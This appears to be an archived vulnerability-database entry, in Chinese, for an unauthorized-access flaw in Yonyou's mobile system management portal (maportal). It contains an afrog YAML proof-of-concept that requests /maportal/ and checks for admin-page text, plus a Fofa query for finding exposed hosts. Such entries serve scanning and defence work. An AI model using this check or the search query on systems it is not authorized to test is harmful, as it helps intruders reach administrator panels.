---
title: 'yonyou-maportal-unauth: 用友移动系统管理 maportal 未授权访问'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou maportal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-maportal-unauth.yaml
biupoc_url: https://poc.biu.life/ti/FbrEgv0Gw2V0Woho7BRBtDKGSdSgvpcfUwB3E6Vuc3RZzj_2HhrXUw4s77c55pd2TChSV7r96anSiJMIW3L3hAzAvDhp9ZnbTGFWTGozi0eBkO1G2ygXS7l_x-Ha1a0
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/2087949.html
- https://blog.csdn.net/qq_36618918/article/details/135522438
- https://wiki.tntsec.com/docs/bug/oa/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8BNC%E5%AD%98%E5%9C%A8accept.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
---

# yonyou-maportal-unauth: 用友移动系统管理 maportal 未授权访问

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FbrEgv0Gw2V0Woho7BRBtDKGSdSgvpcfUwB3E6Vuc3RZzj_2HhrXUw4s77c55pd2TChSV7r96anSiJMIW3L3hAzAvDhp9ZnbTGFWTGozi0eBkO1G2ygXS7l_x-Ha1a0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou maportal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: "移动系统管理"

## PoC

```yaml
id: yonyou-maportal-unauth

info:
  name: 用友移动系统管理 maportal 未授权访问
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: "移动系统管理"
  tags: yonyou,unauth
  created: 2024/01/07

rules:
  r0:
    request:
      method: GET
      path: /maportal/
    expression: response.status == 200 && response.body.bcontains(b"欢迎你") && response.body.bcontains(b"管理员")
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-maportal-unauth-用友移动系统管理-maportal-未授权访问.yaml`](../../pocs/2025/2025_yonyou-maportal-unauth-用友移动系统管理-maportal-未授权访问.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-maportal-unauth.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/2087949.html
- https://blog.csdn.net/qq_36618918/article/details/135522438
- https://wiki.tntsec.com/docs/bug/oa/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8BNC%E5%AD%98%E5%9C%A8accept.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
